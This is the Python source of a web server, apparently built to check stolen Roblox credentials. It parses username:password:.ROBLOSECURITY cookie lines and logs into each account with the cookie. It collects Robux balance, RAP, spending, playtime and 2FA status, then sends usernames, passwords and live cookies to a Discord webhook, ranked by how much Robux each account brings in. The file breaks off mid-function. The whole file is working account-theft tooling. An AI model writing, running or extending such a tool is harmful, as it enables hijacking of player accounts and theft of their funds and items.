from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime, timedelta
import html
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
import json
import os
import re
import threading
import time
import uuid
from urllib.error import HTTPError
from urllib.parse import parse_qs, urlparse
from urllib.request import Request, urlopen

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
INDEX_HTML_PATH = os.path.join(BASE_DIR, "index.html")
STORE_FILE = os.path.join(BASE_DIR, "reydit_bot_store.json")
PORT = int(os.environ.get("SERVER_PORT") or os.environ.get("PORT") or "2000")

# KEY DISESUAIKAN
STATIC_VALID_KEYS = {"admin123"}
DEFAULT_FEATURES = {"web_enabled": True, "fast_enabled": True, "full_enabled": True, "extend_enabled": True}

STATE_LOCK = threading.Lock()
RUNTIME_CONFIG = dict(DEFAULT_FEATURES)
BOT_ACTIVE_KEYS = {}
BOT_SYNCED = False

PLACE_NAME_CACHE = {}
UNIVERSE_NAME_CACHE = {}
CACHE_LOCK = threading.Lock()

TASKS = {}
TASKS_LOCK = threading.Lock()

# Riwayat Checker
CHECKER_HISTORY = []
HISTORY_LOCK = threading.Lock()

def parse_dt(s):
    if not s:
        return None
    clean = str(s).strip()
    for fmt in ("%Y-%m-%d %H:%M:%S", "%Y-%m-%dT%H:%M:%S", "%Y-%m-%d %H:%M", "%Y-%m-%d"):
        try:
            return datetime.strptime(clean[: len(fmt)], fmt)
        except Exception:
            continue
    try:
        return datetime.fromisoformat(clean.replace("Z", "+00:00")).replace(tzinfo=None)
    except Exception:
        return None


def read_store_from_disk():
    if not os.path.exists(STORE_FILE):
        return {}
    try:
        with open(STORE_FILE, "r", encoding="utf-8") as f:
            data = json.load(f)
        return data if isinstance(data, dict) else {}
    except Exception:
        return {}


def get_effective_config():
    disk_data = read_store_from_disk()
    with STATE_LOCK:
        cfg = dict(RUNTIME_CONFIG)
        has_synced = BOT_SYNCED
    for flag in ("web_enabled", "fast_enabled", "full_enabled", "extend_enabled"):
        if flag in disk_data:
            cfg[flag] = bool(disk_data.get(flag))
        elif not has_synced:
            cfg[flag] = DEFAULT_FEATURES[flag]
    return cfg


def is_key_allowed(key):
    now = datetime.now()
    cfg = get_effective_config()
    if not cfg.get("web_enabled", True):
        return False, "Seluruh akses web sedang OFF oleh admin."

    disk_data = read_store_from_disk()
    disk_keys = disk_data.get("keys")
    if isinstance(disk_keys, dict) and key in disk_keys:
        meta = disk_keys.get(key) or {}
        if isinstance(meta, dict):
            if meta.get("disabled") or meta.get("revoked") or meta.get("banned"):
                return False, "Key dinonaktifkan oleh admin."
            exp_raw = meta.get("expires_at") or meta.get("exp") or ""
        else:
            exp_raw = meta
        if not exp_raw or str(exp_raw).strip().lower() in ("permanent", "permanen", "never", "unlimited"):
            return True, ""
        exp = parse_dt(str(exp_raw))
        if exp and exp > now:
            return True, ""
        return False, "Key sudah kedaluwarsa."

    if key in STATIC_VALID_KEYS:
        return True, ""
    return False, "Key salah, tidak terdaftar, atau sudah kedaluwarsa."


def get_key_status_info(key):
    now = datetime.now()
    disk_data = read_store_from_disk()
    disk_keys = disk_data.get("keys")
    if isinstance(disk_keys, dict) and key in disk_keys:
        meta = disk_keys.get(key) or {}
        exp_str = str((meta.get("expires_at") or meta.get("exp") or "") if isinstance(meta, dict) else meta).strip()
        if not exp_str or exp_str.lower() in ("permanent", "permanen", "never", "unlimited"):
            return {"valid": True, "key": key, "expires_at": "Permanen", "remaining_seconds": -1, "remaining_text": "Permanen", "source": "bot_store"}
        exp_dt = parse_dt(exp_str)
        if exp_dt and exp_dt > now:
            rem_sec = int((exp_dt - now).total_seconds())
            hours = rem_sec // 3600
            mins = (rem_sec % 3600) // 60
            secs = rem_sec % 60
            return {"valid": True, "key": key, "expires_at": exp_dt.strftime("%Y-%m-%d %H:%M:%S"), "remaining_seconds": rem_sec, "remaining_text": f"{hours}j {mins}m {secs}d", "source": "bot_store"}
        return {"valid": False, "key": key, "expires_at": exp_str or "-", "remaining_seconds": 0, "remaining_text": "EXPIRED", "message": "Key sudah kedaluwarsa."}

    if key in STATIC_VALID_KEYS:
        return {"valid": True, "key": key, "expires_at": "Permanen (Static)", "remaining_seconds": -1, "remaining_text": "Permanen", "source": "static"}
    return {"valid": False, "key": key, "expires_at": "-", "remaining_seconds": 0, "remaining_text": "Tidak Aktif", "message": "Key tidak terdaftar atau sudah dihapus."}


def parse_line_input(raw_line):
    line = raw_line.strip()
    if not line:
        return None
    cookie_match = re.search(
        r"(_\|WARNING:-DO-NOT-SHARE-THIS\.--Sharing-this-will-allow-someone-to-log-in-as-you-and-to-steal-your-ROBUX-and-items\.\|_[^\s:]+)",
        line,
    )
    if cookie_match:
        cookie_val = cookie_match.group(1)
        prefix = line[: cookie_match.start()].rstrip(":")
        parts = prefix.split(":") if prefix else []
        user = parts[0] if len(parts) >= 1 and parts[0] else "Unknown"
        pwd = ":".join(parts[1:]) if len(parts) >= 2 and parts[1] else "NoPass"
        return user, pwd, cookie_val
    parts = line.split(":")
    if len(parts) >= 3:
        return parts[0] or "Unknown", parts[1] or "NoPass", ":".join(parts[2:]).strip()
    return "Unknown", "NoPass", line


def http_json(url, cookie="", method="GET", payload=None, extra_headers=None, timeout=6, retries=1):
    headers = {
        "User-Agent": "Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36",
        "Accept": "application/json, text/plain, */*",
    }
    if cookie:
        headers["Cookie"] = f".ROBLOSECURITY={cookie}"
    if extra_headers:
        headers.update(extra_headers)
    body = None
    if payload is not None:
        body = json.dumps(payload).encode("utf-8")
        headers["Content-Type"] = "application/json"

    last_exc = None
    for attempt in range(retries + 1):
        try:
            req = Request(url, data=body, headers=headers, method=method)
            with urlopen(req, timeout=timeout) as resp:
                raw = resp.read().decode("utf-8", errors="ignore")
                resp_headers = dict(resp.headers)
                try:
                    parsed = json.loads(raw)
                except Exception:
                    parsed = raw
                return resp.status, parsed, resp_headers
        except HTTPError as e:
            last_exc = e
            if e.code == 403 and "x-csrf-token" in {k.lower() for k in e.headers.keys()}:
                csrf_val = ""
                for hk, hv in e.headers.items():
                    if hk.lower() == "x-csrf-token":
                        csrf_val = hv
                        break
                if csrf_val and attempt < retries:
                    extra_headers = dict(extra_headers or {})
                    extra_headers["x-csrf-token"] = csrf_val
                    continue
            if e.code in (429, 500, 502, 503, 504) and attempt < retries:
                time.sleep(0.2 * (attempt + 1))
                continue
            raise
        except Exception as e:
            last_exc = e
            if attempt < retries:
                time.sleep(0.2 * (attempt + 1))
                continue
            raise
    raise last_exc


def extract_refreshed_cookie(resp_headers, current_cookie):
    joined = "\n".join(v for k, v in resp_headers.items() if k.lower() == "set-cookie")
    m = re.search(r"\.ROBLOSECURITY=([^;\s]+)", joined)
    if m and m.group(1) and m.group(1) != current_cookie:
        return m.group(1), True
    return current_cookie, False


def fetch_avatar_url(user_id):
    if not user_id or str(user_id) == "-":
        return "https://www.roblox.com/Thumbs/Avatar.ashx?x=150&y=150&userId=1"
    fallback = f"https://www.roblox.com/Thumbs/Avatar.ashx?x=150&y=150&userId={user_id}"
    try:
        _, data, _ = http_json(
            f"https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds={user_id}&size=150x150&format=Png&isCircular=false",
            timeout=5, retries=1,
        )
        if isinstance(data, dict) and isinstance(data.get("data"), list) and data["data"]:
            img = data["data"][0].get("imageUrl")
            if img and str(img).startswith("http"):
                return str(img)
    except Exception:
        pass
    return fallback

def fetch_robux(user_id, cookie):
    try:
        _, rb_data, _ = http_json(f"https://economy.roblox.com/v1/users/{user_id}/currency", cookie, timeout=6, retries=1)
        if isinstance(rb_data, dict):
            return int(round(float(rb_data.get("robux") or 0)))
    except Exception:
        pass
    return 0

def fetch_total_rap(user_id, cookie):
    total_rap = 0
    cursor = ""
    seen_cursors = set()
    for _ in range(20):
        url = f"https://inventory.roblox.com/v1/users/{user_id}/assets/collectibles?sortOrder=Asc&limit=100"
        if cursor:
            url += f"&cursor={cursor}"
        try:
            _, col_data, _ = http_json(url, cookie, timeout=6, retries=1)
            if not isinstance(col_data, dict):
                break
            items = col_data.get("data")
            if isinstance(items, list):
                for item in items:
                    if isinstance(item, dict):
                        rap_val = item.get("recentAveragePrice")
                        if rap_val is not None:
                            total_rap += int(round(float(rap_val)))
            next_cursor = col_data.get("nextPageCursor")
            if not next_cursor or next_cursor in seen_cursors:
                break
            seen_cursors.add(next_cursor)
            cursor = next_cursor
        except Exception:
            break
    return total_rap

def extract_tx_robux_amount(tx):
    currency_obj = tx.get("currency") if isinstance(tx.get("currency"), dict) else {}
    raw_val = currency_obj.get("amount")
    if raw_val is None:
        raw_val = tx.get("amount")
    if raw_val is None:
        return 0
    try:
        return abs(int(round(float(raw_val))))
    except Exception:
        return 0

def extract_tx_place_id(tx):
    for key in ("placeId", "universeId", "rootPlaceId"):
        val = tx.get(key)
        if val:
            try:
                pid = int(val)
                if pid > 0:
                    return pid
            except Exception:
                pass
    for container_key in ("place", "universe", "product", "item", "seller", "details"):
        sub = tx.get(container_key)
        if isinstance(sub, dict):
            for k in ("placeId", "rootPlaceId", "universeId", "id"):
                if sub.get(k):
                    try:
                        pid = int(sub[k])
                        if pid > 0:
                            return pid
                    except Exception:
                        pass
    return 0

def extract_tx_item_name(tx):
    item_obj = tx.get("item") if isinstance(tx.get("item"), dict) else {}
    details_obj = tx.get("details") if isinstance(tx.get("details"), dict) else {}
    product_obj = tx.get("product") if isinstance(tx.get("product"), dict) else {}
    raw_name = (item_obj.get("name") or tx.get("itemName") or details_obj.get("name")
                or product_obj.get("name") or tx.get("productName") or "")
    clean_name = str(raw_name).strip()
    if clean_name:
        return clean_name
    tx_type = str(tx.get("transactionType") or tx.get("type") or "").strip()
    return tx_type if tx_type else "Item"

def batch_resolve_universe_names(universe_ids, cookie=""):
    result = {}
    missing = []
    seen = set()
    for raw_uid in universe_ids:
        try:
            uid = int(raw_uid or 0)
        except Exception:
            uid = 0
        if uid <= 0 or uid in seen:
            continue
        seen.add(uid)
        with CACHE_LOCK:
            if uid in UNIVERSE_NAME_CACHE:
                result[uid] = UNIVERSE_NAME_CACHE[uid]
            else:
                missing.append(uid)
    for start in range(0, len(missing), 50):
        chunk = missing[start:start + 50]
        joined = ",".join(str(x) for x in chunk)
        try:
            _, g_data, _ = http_json(f"https://games.roblox.com/v1/games?universeIds={joined}", cookie, timeout=6, retries=1)
            rows = g_data.get("data") if isinstance(g_data, dict) else []
            if isinstance(rows, list):
                for row in rows:
                    if not isinstance(row, dict):
                        continue
                    uid = int(row.get("id") or 0)
                    g_name = str(row.get("name") or "").strip()
                    if uid > 0 and g_name:
                        with CACHE_LOCK:
                            UNIVERSE_NAME_CACHE[uid] = g_name
                        result[uid] = g_name
        except Exception:
            pass
    for uid in missing:
        if uid not in result:
            result[uid] = f"Universe #{uid}"
    return result

# PERBAIKAN: Deep resolution nama game
def resolve_place_name(place_id, cookie=""):
    try:
        pid = int(place_id or 0)
    except Exception:
        return ""
    if pid <= 0:
        return ""
    with CACHE_LOCK:
        if pid in PLACE_NAME_CACHE and not str(PLACE_NAME_CACHE[pid]).startswith("Place #"):
            return PLACE_NAME_CACHE[pid]
            
    place_name = ""
    
    # 1. Coba lewat Universe ID
    universe_id = None
    try:
        _, u_data, _ = http_json(f"https://apis.roblox.com/universes/v1/places/{pid}/universe", cookie, timeout=6, retries=1)
        if isinstance(u_data, dict) and u_data.get("universeId"):
            universe_id = int(u_data["universeId"])
    except Exception:
        pass
    
    if universe_id:
        u_map = batch_resolve_universe_names([universe_id], cookie)
        u_name = u_map.get(universe_id, "")
        if u_name and not u_name.startswith("Universe #"):
            place_name = u_name
            
    # 2. Fallback ke Place Details
    if not place_name:
        try:
            _, p_data, _ = http_json(f"https://games.roblox.com/v1/games/multiget-place-details?placeIds={pid}", cookie, timeout=6, retries=1)
            if isinstance(p_data, list) and p_data:
                p_name = (p_data[0].get("name") or "").strip()
                if p_name:
                    place_name = p_name
        except Exception:
            pass
            
    # 3. Fallback ke Universe Details (jika place details gagal)
    if not place_name and universe_id:
        try:
            _, g_data, _ = http_json(f"https://games.roblox.com/v1/games?universeIds={universe_id}", cookie, timeout=6, retries=1)
            if isinstance(g_data, dict) and g_data.get("data"):
                g_name = (g_data["data"][0].get("name") or "").strip()
                if g_name:
                    place_name = g_name
        except Exception:
            pass

    # 4. Fallback ke Product Info (jika ini developer product)
    if not place_name:
        try:
            _, dp_data, _ = http_json(f"https://apis.roblox.com/developer-products/v1/developer-products/{pid}/details", timeout=6, retries=1)
            if isinstance(dp_data, dict) and dp_data.get("name"):
                place_name = f"Prod: {dp_data['name']}"
        except Exception:
            pass

    if not place_name:
        place_name = f"Unknown Map ({pid})"
        
    with CACHE_LOCK:
        PLACE_NAME_CACHE[pid] = place_name
    return place_name


def format_playtime_duration(total_seconds):
    sec = max(0, int(total_seconds))
    if sec <= 0:
        return "0 Detik"
    days = sec // 86400
    hours = (sec % 86400) // 3600
    minutes = (sec % 3600) // 60
    rem_sec = sec % 60
    parts = []
    if days > 0:
        parts.append(f"{days} Hari")
    if hours > 0:
        parts.append(f"{hours} Jam")
    if minutes > 0:
        parts.append(f"{minutes} Menit")
    if rem_sec > 0 or not parts:
        parts.append(f"{rem_sec} Detik")
    return " ".join(parts)

def _parse_playtime_seconds(entry):
    if not isinstance(entry, dict):
        return 0
    for key in ("playtimeSeconds", "totalPlaytimeSeconds", "timePlayedSeconds", "durationSeconds", "elapsedSeconds", "seconds"):
        val = entry.get(key)
        if val is not None:
            try:
                v = int(round(float(val)))
                if v > 0:
                    return v
            except Exception:
                pass
    return 0

def fetch_game_playtimes(user_id, cookie):
    playtime_by_universe = {}
    name_by_universe = {}
    playtime_endpoints = [
        f"https://apis.roblox.com/game-playtime/v1/users/{user_id}/games?limit=100",
        f"https://games.roblox.com/v1/games/recent-games?userId={user_id}&limit=100",
    ]
    for ep in playtime_endpoints:
        cursor = ""
        seen_cursors = set()
        for _ in range(3):
            sep = "&" if "?" in ep else "?"
            url = f"{ep}{sep}cursor={cursor}" if cursor else ep
            try:
                _, pt_data, _ = http_json(url, cookie, timeout=6, retries=1)
                if not isinstance(pt_data, dict):
                    break
                rows = pt_data.get("data") or pt_data.get("games") or pt_data.get("items") or pt_data.get("recentGames") or []
                if not isinstance(rows, list) or not rows:
                    break
                for row in rows:
                    if not isinstance(row, dict):
                        continue
                    uid = int(row.get("universeId") or row.get("id") or 0)
                    sec = _parse_playtime_seconds(row)
                    g_name = str(row.get("name") or row.get("gameName") or "").strip()
                    if uid > 0:
                        if sec > 0 or uid not in playtime_by_universe:
                            playtime_by_universe[uid] = max(playtime_by_universe.get(uid, 0), sec)
                        if g_name and not g_name.isdigit():
                            name_by_universe[uid] = g_name
                nxt = pt_data.get("nextPageCursor")
                if not nxt or nxt in seen_cursors:
                    break
                seen_cursors.add(nxt)
                cursor = nxt
            except Exception:
                break
        if playtime_by_universe:
            break
    all_uids = list(playtime_by_universe.keys())
    if all_uids:
        resolved_names = batch_resolve_universe_names(all_uids, cookie)
        for uid, r_name in resolved_names.items():
            if r_name and not r_name.startswith("Universe #"):
                if uid not in name_by_universe or name_by_universe[uid].startswith("Universe #"):
                    name_by_universe[uid] = r_name
    game_playtimes = []
    total_seconds = 0
    for uid, sec in playtime_by_universe.items():
        if sec <= 0:
            continue
        total_seconds += sec
        game_name = name_by_universe.get(uid) or f"Universe #{uid}"
        game_playtimes.append({"universe_id": uid, "game_name": game_name, "seconds": sec, "playtime_text": format_playtime_duration(sec)})
    game_playtimes.sort(key=lambda x: x["seconds"], reverse=True)
    return {
        "total_playtime_seconds": total_seconds,
        "total_playtime_text": format_playtime_duration(total_seconds),
        "game_playtimes": game_playtimes,
        "playtime_summary": " | ".join(f"{g['game_name']}: {g['playtime_text']}" for g in game_playtimes) if game_playtimes else "Tidak ada data",
    }


def fetch_spend_by_map_and_totals(user_id, cookie, include_spend_details=True):
    def _fetch_summary():
        p, i, t = 0, 0, 0
        for tf in ("Year", "Month"):
            try:
                _, tx_sum, _ = http_json(
                    f"https://economy.roblox.com/v2/users/{user_id}/transaction-totals?timeFrame={tf}&transactionType=summary",
                    cookie, timeout=6, retries=1,
                )
                if isinstance(tx_sum, dict):
                    if tx_sum.get("pendingRobuxTotal") is not None and p == 0:
                        p = abs(int(round(float(tx_sum["pendingRobuxTotal"]))))
                    if tx_sum.get("incomingRobuxTotal") is not None and i == 0:
                        i = abs(int(round(float(tx_sum["incomingRobuxTotal"]))))
                    if tx_sum.get("purchasesTotal") is not None and t == 0:
                        t = abs(int(round(float(tx_sum["purchasesTotal"]))))
                    if p > 0 or i > 0 or t > 0:
                        break
            except Exception:
                continue
        return p, i, t

    if not include_spend_details:
        p, i, t = _fetch_summary()
        return {"pending_robux": p, "incoming": i, "game_spend": t, "game_spends": [], "spend_detail_lines": [], "spend_map_summary": "Tidak dicek"}

    all_txs = []

    def _fetch_transactions():
        cursor = ""
        seen_cursors = set()
        for _ in range(6):
            url = f"https://economy.roblox.com/v2/users/{user_id}/transactions?transactionType=Purchase&limit=100"
            if cursor:
                url += f"&cursor={cursor}"
            try:
                _, tx_list, _ = http_json(url, cookie, timeout=6, retries=1)
                if not isinstance(tx_list, dict):
                    break
                rows = tx_list.get("data")
                if not isinstance(rows, list) or not rows:
                    break
                for tx in rows:
                    if not isinstance(tx, dict):
                        continue
                    amt = extract_tx_robux_amount(tx)
                    if amt <= 0:
                        continue
                    all_txs.append({"amount": amt, "item_name": extract_tx_item_name(tx), "place_id": extract_tx_place_id(tx)})
                next_cursor = tx_list.get("nextPageCursor")
                if not next_cursor or next_cursor in seen_cursors:
                    break
                seen_cursors.add(next_cursor)
                cursor = next_cursor
            except Exception:
                break

    with ThreadPoolExecutor(max_workers=2) as pool:
        f_sum = pool.submit(_fetch_summary)
        f_tx = pool.submit(_fetch_transactions)
        try:
            pending_robux, incoming, totals_spend = f_sum.result()
        except Exception:
            pending_robux, incoming, totals_spend = 0, 0, 0
        try:
            f_tx.result()
        except Exception:
            pass

    unique_places = sorted({t["place_id"] for t in all_txs if t["place_id"] > 0})
    if unique_places:
        def _resolve_safe(pid):
            try:
                resolve_place_name(pid, cookie)
            except Exception:
                pass
        with ThreadPoolExecutor(max_workers=10) as ppool:
            list(ppool.map(_resolve_safe, unique_places))

    map_spend = {}
    map_items = {}
    purchases_sum = 0
    
    for t in all_txs:
        amt = t["amount"]
        purchases_sum += amt
        item_name = t["item_name"]
        place_id = t["place_id"]
        if place_id > 0:
            map_name = resolve_place_name(place_id, cookie)
            map_spend[map_name] = map_spend.get(map_name, 0) + amt
            map_items.setdefault(map_name, {})
            map_items[map_name][item_name] = map_items[map_name].get(item_name, 0) + amt

    game_spend = totals_spend if totals_spend > 0 else purchases_sum
    sorted_maps = sorted(map_spend.items(), key=lambda x: x[1], reverse=True)
    game_spends = []
    spend_detail_lines = []
    
    for map_name, rb in sorted_maps:
        items_dict = map_items.get(map_name) or {}
        sorted_items = sorted(items_dict.items(), key=lambda x: x[1], reverse=True)
        item_list = []
        for i_name, i_rb in sorted_items:
            line_str = f"{map_name} → {i_name}: {i_rb:,} Robux"
            item_list.append({"map_name": map_name, "item_name": i_name, "robux": i_rb, "line": line_str})
            spend_detail_lines.append(line_str)
        game_spends.append({
            "game_name": map_name, "map_name": map_name, "robux": rb, "items": item_list,
            "items_summary": ", ".join(f"{i['item_name']}: {i['robux']:,} Robux" for i in item_list),
        })

    return {
        "pending_robux": pending_robux, "incoming": incoming, "game_spend": game_spend,
        "game_spends": game_spends, "spend_detail_lines": spend_detail_lines,
        "spend_map_summary": " || ".join(spend_detail_lines) if spend_detail_lines else "Tidak ada riwayat spend",
    }


def fetch_security_details(user_id, cookie):
    has_authenticator = has_email_2fa = False
    other_2fa = []

    def _twostep():
        nonlocal has_authenticator, has_email_2fa
        try:
            _, cfg, _ = http_json(f"https://twostepverification.roblox.com/v1/users/{user_id}/configuration", cookie, timeout=6, retries=1)
            if isinstance(cfg, dict):
                if cfg.get("authenticatorEnabled"):
                    has_authenticator = True
                if cfg.get("emailCodeEnabled"):
                    has_email_2fa = True
                if cfg.get("smsEnabled"):
                    other_2fa.append("SMS 2FA")
                if cfg.get("securityKeyEnabled"):
                    other_2fa.append("Security Key")
                if cfg.get("passkeyEnabled"):
                    other_2fa.append("Passkey")
        except Exception:
            pass

    with ThreadPoolExecutor(max_workers=1) as sp:
        sp.submit(_twostep).result()

    twofa_parts = []
    if has_authenticator:
        twofa_parts.append("Authenticator")
    if has_email_2fa:
        twofa_parts.append("Email 2FA")
    twofa_parts.extend(other_2fa)
    
    return {
        "two_fa_status": "On" if (has_authenticator or has_email_2fa or other_2fa) else "Off",
        "twofa_type": " + ".join(twofa_parts) if twofa_parts else "Off"
    }


def check_account_data(raw_line, index, mode="fast", options=None):
    parsed = parse_line_input(raw_line)
    if not parsed:
        return {"index": index, "valid": False, "mode": mode}

    cred_user, cred_pass, cookie = parsed
    opts = options or {}

    try:
        st_code, auth_data, auth_headers = http_json(
            "https://users.roblox.com/v1/users/authenticated", cookie, timeout=6, retries=1
        )
        if st_code != 200 or not isinstance(auth_data, dict) or not auth_data.get("id"):
            return {"index": index, "valid": False, "mode": mode}

        refreshed_cookie, was_refreshed = extract_refreshed_cookie(auth_headers, cookie)
        active_cookie = refreshed_cookie if was_refreshed else cookie

        user_id = auth_data["id"]
        username = auth_data.get("name") or cred_user or "Unknown"

        if mode == "fast":
            with ThreadPoolExecutor(max_workers=4) as pool:
                f_avatar = pool.submit(fetch_avatar_url, user_id)
                f_robux = pool.submit(fetch_robux, user_id, active_cookie)
                f_rap = pool.submit(fetch_total_rap, user_id, active_cookie)
                f_pending = pool.submit(
                    lambda: fetch_spend_by_map_and_totals(user_id, active_cookie, include_spend_details=False)["pending_robux"]
                )
                try:
                    avatar_url = f_avatar.result()
                except Exception:
                    avatar_url = f"https://www.roblox.com/Thumbs/Avatar.ashx?x=150&y=150&userId={user_id}"
                robux = f_robux.result()
                total_rap = f_rap.result()
                pending_robux = f_pending.result()

            summary_str = f"Robux: {robux:,} | Pending: {pending_robux:,} | RAP: {total_rap:,}"
            return {
                "index": index, "valid": True, "mode": "fast",
                "user_id": user_id, "username": username, "cred_password": cred_pass,
                "cookie": active_cookie, "cookie_refreshed": was_refreshed,
                "avatar_url": avatar_url, "robux": robux, "pending_robux": pending_robux,
                "total_rap": total_rap, "incoming": 0,
                "game_spend": 0, "game_spends": [], "game_playtimes": [], "playtime_summary": "-",
                "two_fa_status": "-", "twofa_type": "-",
                "summary_text": summary_str,
            }

        check_spend = opts.get("check_spend", True) is not False
        check_2fa = opts.get("check_2fa", True) is not False
        check_playtime = opts.get("check_playtime", True) is not False

        with ThreadPoolExecutor(max_workers=5) as pool:
            f_avatar = pool.submit(fetch_avatar_url, user_id)
            f_robux = pool.submit(fetch_robux, user_id, active_cookie)
            f_rap = pool.submit(fetch_total_rap, user_id, active_cookie)
            f_spend = pool.submit(fetch_spend_by_map_and_totals, user_id, active_cookie, check_spend)
            f_playtime = pool.submit(fetch_game_playtimes, user_id, active_cookie) if check_playtime else None

            try:
                avatar_url = f_avatar.result()
            except Exception:
                avatar_url = f"https://www.roblox.com/Thumbs/Avatar.ashx?x=150&y=150&userId={user_id}"
            robux = f_robux.result()
            total_rap = f_rap.result()
            spend_info = f_spend.result()
            if f_playtime:
                playtime_info = f_playtime.result()
            else:
                playtime_info = {"game_playtimes": [], "playtime_summary": "Dinonaktifkan", "total_playtime_text": "-"}

        pending_robux = spend_info.get("pending_robux", 0)
        incoming_val = spend_info.get("incoming", 0)
        game_spend = spend_info.get("game_spend", 0) if check_spend else 0
        game_spends = spend_info.get("game_spends", []) if check_spend else []

        if check_2fa:
            sec_info = fetch_security_details(user_id, active_cookie)
        else:
            sec_info = {"two_fa_status": "-", "twofa_type": "Dinonaktifkan"}

        summary_str = (
            f"Robux: {robux:,} | Pending: {pending_robux:,} | RAP: {total_rap:,} | "
            f"Spend: {game_spend:,} | Incoming: {incoming_val:,} | "
            f"2FA: {sec_info['two_fa_status']} ({sec_info['twofa_type']})"
        )

        return {
            "index": index, "valid": True, "mode": "full",
            "user_id": user_id, "username": username, "cred_password": cred_pass,
            "cookie": active_cookie, "cookie_refreshed": was_refreshed,
            "avatar_url": avatar_url, "robux": robux, "pending_robux": pending_robux,
            "total_rap": total_rap, "game_spend": game_spend, "game_spends": game_spends,
            "game_playtimes": playtime_info.get("game_playtimes", []),
            "playtime_summary": playtime_info.get("playtime_summary", "-"),
            "total_playtime_text": playtime_info.get("total_playtime_text", "-"),
            "incoming": incoming_val,
            "two_fa_status": sec_info["two_fa_status"], "twofa_type": sec_info["twofa_type"],
            "summary_text": summary_str,
        }
    except Exception:
        return {"index": index, "valid": False, "mode": mode}


def run_task_worker(task_id, lines, webhook_url, mode, options=None):
    opts = options or {}
    with TASKS_LOCK:
        task = TASKS.get(task_id)
        if not task:
            return
        task["running"] = True
        task["current_index"] = 0

    def _process_one(idx, line):
        with TASKS_LOCK:
            if task.get("stop_requested"):
                return None
        try:
            res = check_account_data(line, idx, mode=mode, options=opts)
        except Exception:
            res = {"index": idx, "valid": False, "mode": mode}
        if res is None:
            return None
        with TASKS_LOCK:
            task["results"].append(res)
            try:
                task["results"].sort(key=lambda r: r.get("index", 0))
            except Exception:
                pass
            task["current_index"] = len(task["results"])
            
        return res

    executor = ThreadPoolExecutor(max_workers=16)
    try:
        futures = [executor.submit(_process_one, idx, line) for idx, line in enumerate(lines, start=1)]
        for fut in as_completed(futures):
            with TASKS_LOCK:
                stop_now = bool(task.get("stop_requested"))
            if stop_now:
                break
            try:
                fut.result(timeout=45)
            except Exception:
                pass
    except Exception:
        pass
    finally:
        executor.shutdown(wait=False, cancel_futures=True)
        with TASKS_LOCK:
            task["running"] = False
            
            valid_results = [r for r in task["results"] if r.get("valid")]
            valid_results.sort(key=lambda x: x.get("index", 0))
            
            if webhook_url and valid_results:
                def _send_sequential_webhooks():
                    incoming_kr = {"min_1": 0, "plus_1": 0, "plus_10": 0}
                    kr_accounts = {"-1kr": [], "1kr+": [], "10kr+": []}
                    
                    for r in valid_results:
                        try:
                            send_discord_webhook(webhook_url, r, mode=mode, options=opts)
                            inc = int(r.get("incoming") or 0)
                            if inc < 1000:
                                incoming_kr["min_1"] += 1
                                kr_accounts["-1kr"].append(r)
                            elif inc < 10000:
                                incoming_kr["plus_1"] += 1
                                kr_accounts["1kr+"].append(r)
                            else:
                                incoming_kr["plus_10"] += 1
                                kr_accounts["10kr+"].append(r)
                            time.sleep(1.2)
                        except Exception:
                            pass
                            
                    try:
                        send_webhook_summary(webhook_url, incoming_kr, len(valid_results))
                        time.sleep(1.5)
                    except Exception:
                        pass
                        
                    for kr_type, accs in kr_accounts.items():
                        if not accs:
                            continue
                        
                        fname = f"akun_{kr_type.replace('+','plus')}.txt"
                        content = f"=== DATA AKUN INCOMING {kr_type.upper()} ===\n"
                        content += f"Total Akun: {len(accs)}\n"
                        content += "="*40 + "\n\n"
                        for i, r in enumerate(accs, 1):
                            content += f"{i}. Username: {r['username']} | Incoming: {r['incoming']:,}\n"
                            content += f"   Data: {r['username']}:{r['cred_password']}:{r['cookie']}\n\n"
                        
                        try:
                            send_discord_file(webhook_url, fname, content)
                            time.sleep(1.5)
                        except Exception:
                            pass
                        
                threading.Thread(target=_send_sequential_webhooks, daemon=True).start()

            if valid_results:
                history_entry = {
                    "id": str(uuid.uuid4()),
                    "time": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
                    "mode": mode,
                    "results": valid_results
                }
                with HISTORY_LOCK:
                    CHECKER_HISTORY.insert(0, history_entry)
                    del CHECKER_HISTORY[15:]


def send_discord_webhook(webhook_url, info, mode, options=None):
    if not webhook_url or not webhook_url.strip().startswith("http"):
        return
    try:
        username = info.get("username") or "Unknown"
        password = info.get("cred_password") or "NoPass"
        cookie_val = info.get("cookie") or ""
        
        if mode == "fast":
            desc = (
                f"**Username:** `{username}`\n"
                f"**Password:** `{password}`\n"
                f"**Robux:** `{int(info.get('robux') or 0):,}`\n"
                f"**Pending:** `{int(info.get('pending_robux') or 0):,}`\n"
                f"**RAP:** `{int(info.get('total_rap') or 0):,}`\n"
                f"**Data:**\n```{username}:{password}:{cookie_val}```"
            )
            title = f"⚡ Cepat Valid — {username}"
        else:
            desc = (
                f"**Username:** `{username}`\n"
                f"**Password:** `{password}`\n"
                f"**Robux:** `{int(info.get('robux') or 0):,}`\n"
                f"**Pending:** `{int(info.get('pending_robux') or 0):,}`\n"
                f"**RAP:** `{int(info.get('total_rap') or 0):,}`\n"
                f"**Spend:** `{int(info.get('game_spend') or 0):,}`\n"
                f"**2FA:** `{info.get('two_fa_status') or 'Off'} ({info.get('twofa_type') or '-'})`\n"
                f"**Data:**\n```{username}:{password}:{cookie_val}```"
            )
            title = f"🔥 Lengkap Valid — {username}"

        embed = {
            "title": title,
            "description": desc,
            "color": 2448363,
            "thumbnail": {"url": info.get("avatar_url") or ""},
        }
        http_json(webhook_url.strip(), method="POST", payload={"embeds": [embed]}, timeout=10, retries=1)
    except Exception:
        pass


def send_webhook_summary(webhook_url, kr_stats, total_valid):
    if not webhook_url or not webhook_url.strip().startswith("http"):
        return
    try:
        desc = (
            f"**Total Valid:** `{total_valid} Akun`\n"
            f"**Incoming Summary:**\n"
            f"- 🔻 **-1kr** ( < 1.000 ) : `{kr_stats['min_1']} Akun`\n"
            f"- 🔹 **1kr+** ( 1.000 - 9.999 ) : `{kr_stats['plus_1']} Akun`\n"
            f"- 🔥 **10kr+** ( > 10.000 ) : `{kr_stats['plus_10']} Akun`"
        )
        embed = {
            "title": "📊 Ringkasan Hasil Checker",
            "description": desc,
